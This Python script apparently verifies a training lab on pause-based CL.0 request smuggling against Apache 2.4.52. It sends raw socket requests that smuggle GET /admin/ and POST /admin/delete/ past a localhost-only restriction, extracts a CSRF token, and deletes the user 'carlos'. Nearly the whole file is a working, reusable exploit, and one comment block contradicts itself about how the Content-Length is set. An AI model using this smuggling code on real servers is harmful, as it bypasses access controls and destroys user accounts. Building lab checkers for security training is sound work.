#!/usr/bin/env python3
"""Verify the pause-based CL.0 request smuggling lab (Apache 2.4.52).

Mirrors the official Turbo Intruder solution:
  1. Login -> session cookie + csrf.
  2. GET /resources -> 301 (confirms the redirect vector).
  3. On ONE keep-alive connection, send:
       POST /resources  (CL = len(smuggled), Connection: keep-alive)
       <pause longer than Apache's internal timeout after the header block>
       GET /admin/ HTTP/1.1 Host: localhost
     Apache 2.4.52 treats the POST as CL.0 on the redirect endpoint, closes
     that request early, and parses the smuggled GET as a NEW request with
     REMOTE_ADDR=127.0.0.1 -> admin panel accessible.
  4. Repeat with smuggled POST /admin/delete/ (csrf + username=carlos).
  5. Verify carlos is gone (admin panel no longer lists / delete returns
     "not found" on second attempt, or /admin reflects deletion).

The pause is configurable (PAUSE_SECONDS env, default 3 for the lab so tests
run fast; the real Apache bug needs >~1s, and the official lab uses 61s).
"""
import os
import re
import sys
import time
import socket
import hashlib

HOST = os.environ.get('LAB_HOST', '127.0.0.1')
PORT = int(os.environ.get('LAB_PORT', '6600'))
PAUSE = float(os.environ.get('PAUSE_SECONDS', '61'))

PASS = 0
FAIL = 0

def check(name, cond, detail=''):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f'[OK]   {name}' + (f' -- {detail}' if detail else ''))
    else:
        FAIL += 1
        print(f'[FAIL] {name}' + (f' -- {detail}' if detail else ''))


def recv_until_idle(sock, idle=5.0, max_wait=30.0):
    """Read until no data for `idle` seconds or max_wait reached."""
    sock.settimeout(idle)
    data = b''
    start = time.time()
    while time.time() - start < max_wait:
        try:
            chunk = sock.recv(65536)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            break
        except (ConnectionError, OSError):
            break  # server closed/reset — data collected is enough
    return data


def parse_resp(raw):
    """Split raw bytes into (status_code, headers_dict, body)."""
    if not raw:
        return None, {}, b''
    head, _, body = raw.partition(b'\r\n\r\n')
    lines = head.split(b'\r\n')
    try:
        code = int(lines[0].split(b' ')[1])
    except (IndexError, ValueError):
        code = 0
    headers = {}
    for l in lines[1:]:
        if b':' in l:
            k, _, v = l.partition(b':')
            headers[k.decode().strip().lower()] = v.decode().strip()
    return code, headers, body


def login():
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.sendall(b'GET /login HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n')
    raw = recv_until_idle(s)
    s.close()
    code, headers, body = parse_resp(raw)
    m = re.search(r'session=([^;]+)', headers.get('set-cookie', ''))
    return m.group(1) if m else None


def simple_get(path, cookie=None):
    s = socket.create_connection((HOST, PORT), timeout=10)
    h = f'GET {path} HTTP/1.1\r\nHost: localhost\r\n'
    if cookie:
        h += f'Cookie: session={cookie}\r\n'
    h += 'Connection: close\r\n\r\n'
    s.sendall(h.encode())
    raw = recv_until_idle(s)
    s.close()
    return parse_resp(raw)


def pause_smuggle(cookie, smuggled):
    """Send POST /resources with smuggled bytes as body, pause, read responses."""
    outer_head = (
        f'POST /resources HTTP/1.1\r\n'
        f'Host: localhost\r\n'
        f'Cookie: session={cookie}\r\n'
        f'Connection: keep-alive\r\n'
        f'Content-Type: application/x-www-form-urlencoded\r\n'
        f'Content-Length: {len(smuggled)}\r\n'
        f'\r\n'
    ).encode()
    return pause_smuggle_raw(cookie, outer_head, smuggled)


def pause_smuggle_raw(cookie, outer_head, smuggled):
    """Send outer_head, pause, then send smuggled bytes. Read all responses."""
    s = socket.create_connection((HOST, PORT), timeout=PAUSE + 15)
    s.sendall(outer_head)
    # PAUSE after the header block (Turbo Intruder pauseMarker behaviour).
    # Apache 2.4.52 on a redirect endpoint treats this as CL.0 and closes
    # the request early; the smuggled bytes are parsed as the next request.
    time.sleep(PAUSE)
    s.sendall(smuggled)
    raw = recv_until_idle(s, idle=5.0, max_wait=30.0)
    s.close()
    # Split raw into multiple HTTP responses
    responses = []
    while raw:
        code, headers, body = parse_resp(raw)
        responses.append((code, headers, body))
        # advance past this response using Content-Length
        cl = headers.get('content-length')
        if cl is None:
            break
        total = raw.find(b'\r\n\r\n') + 4 + int(cl)
        if total >= len(raw):
            break
        raw = raw[total:]
    return responses


def main():
    print('=== Lab: Server-side pause-based request smuggling (EXPERT) ===')
    print(f'Apache 2.4.52 at {HOST}:{PORT}, pause={PAUSE}s\n')

    # Step 1: login
    cookie = login()
    check('Login -> session cookie', cookie is not None, f'cookie={cookie}')

    # Step 2: confirm redirect vector
    code, headers, body = simple_get('/resources', cookie)
    check('GET /resources -> 301 redirect (pause-based vector)',
          code == 301 and '/resources/' in headers.get('location', ''),
          f'code={code} loc={headers.get("location")}')

    # Step 3: normal admin access is blocked (403, not localhost)
    code, headers, body = simple_get('/admin', cookie)
    check('GET /admin from outside -> 403 (localhost only)',
          code == 403, f'code={code}')

    # Step 4: pause-based CL.0 smuggle GET /admin/ with Host: localhost
    smuggled = (
        b'GET /admin/ HTTP/1.1\r\n'
        b'Host: localhost\r\n'
        b'X-Smuggled: 1\r\n'
        b'Cookie: session=' + (cookie or '').encode() + b'\r\n'
        b'Connection: close\r\n\r\n'
    )
    resps = pause_smuggle(cookie, smuggled)
    codes = [r[0] for r in resps]
    admin_ok = any(r[0] == 200 and b'Admin Panel' in r[2] for r in resps)
    check('Smuggled GET /admin/ -> admin panel (200) reached via CL.0 desync',
          admin_ok, f'response codes={codes}')

    # Extract csrf from the admin panel HTML
    csrf = None
    for c, h, b in resps:
        if c == 200 and b'Admin Panel' in b:
            m = re.search(rb'name="csrf" value="([^"]+)"', b)
            if m:
                csrf = m.group(1).decode()
    check('CSRF token extracted from smuggled admin panel', csrf is not None,
          f'csrf={csrf}')

    # Step 5: smuggle POST /admin/delete/ to delete carlos
    if csrf:
        delete_body = f'csrf={csrf}&username=carlos'.encode()
        # The smuggled request must END with \r\n\r\n so Apache's parser
        # sees a complete header block. The outer POST /resources uses
        # pauseMarker on its own Content-Length line, so the smuggled
        # body is parsed as a fresh request after the pause.
        smuggled2 = (
            b'POST /admin/delete/ HTTP/1.1\r\n'
            b'Host: localhost\r\n'
            b'X-Smuggled: 1\r\n'
            b'Cookie: session=' + (cookie or '').encode() + b'\r\n'
            b'Content-Type: application/x-www-form-urlencoded\r\n'
            b'Content-Length: ' + str(len(delete_body)).encode() + b'\r\n'
            b'Connection: close\r\n\r\n'
        ) + delete_body
        # In the official lab, the OUTER POST /resources has its OWN correct
        # Content-Length (covering only its empty body), and the smuggled
        # request goes in the bytes AFTER that body — Apache's CL.0 bug on
        # the redirect endpoint means it does not wait for the outer body,
        # so the smuggled request is parsed as a new request. We model this
        # by sending: outer headers (CL=0) + smuggled request. The pause
        # happens after the outer header block.
        # The outer POST /resources body must CONTAIN the smuggled request
        # (that is the actual CL.0 attack: outer CL covers the smuggled bytes,
        # but Apache's redirect-endpoint pause bug parses them as a new
        # request instead of waiting for the body).
        # The official Turbo Intruder payload puts the smuggled request in
        # the BODY of the outer POST /resources (outer CL = len(smuggled)).
        # Apache 2.4.52's pause bug on the redirect endpoint parses those
        # body bytes as a NEW request after the pause. Crucially the outer
        # CL must be LARGER than the smuggled request so Apache waits,
        # then the pause makes it give up and parse the smuggled request.
        # We replicate by sending outer (CL=len(smuggled2)+pad) then smuggled2
        # as the body bytes after the pause.
        pad2 = b'\r\n' + b'Z' * 200
        outer2 = (
            b'POST /resources HTTP/1.1\r\n'
            b'Host: localhost\r\n'
            b'Cookie: session=' + (cookie or '').encode() + b'\r\n'
            b'Content-Type: application/x-www-form-urlencoded\r\n'
            b'Content-Length: ' + str(len(smuggled2) + len(pad2)).encode() + b'\r\n'
            b'Connection: keep-alive\r\n\r\n'
        )
        smuggled2 = smuggled2 + pad2
        resps2 = pause_smuggle_raw(cookie, outer2, smuggled2)
        codes2 = [r[0] for r in resps2]
        deleted = any(r[0] == 200 and b'deleted' in r[2].lower() for r in resps2)
        check('Smuggled POST /admin/delete/ -> carlos deleted',
              deleted, f'codes={codes2}')

        # Step 6: verify carlos is gone — GET /users should not list carlos
        code_u, _, body_u = simple_get('/users', cookie)
        gone = b'carlos' not in (body_u or b'')
        check('Carlos removed from user list after delete',
              gone, f'users_body_has_carlos={b"carlos" in (body_u or b"")}')
    else:
        check('Smuggled POST /admin/delete/ -> carlos deleted', False, 'no csrf')
        check('Second delete attempt -> 404 (carlos already gone)', False, 'no csrf')

    print()
    print('=' * 40)
    print(f'RESULT: {"SOLVED" if FAIL == 0 else "FAILED"} ({PASS} passed, {FAIL} failed)')
    print('=' * 40)
    sys.exit(0 if FAIL == 0 else 1)


if __name__ == '__main__':
    main()
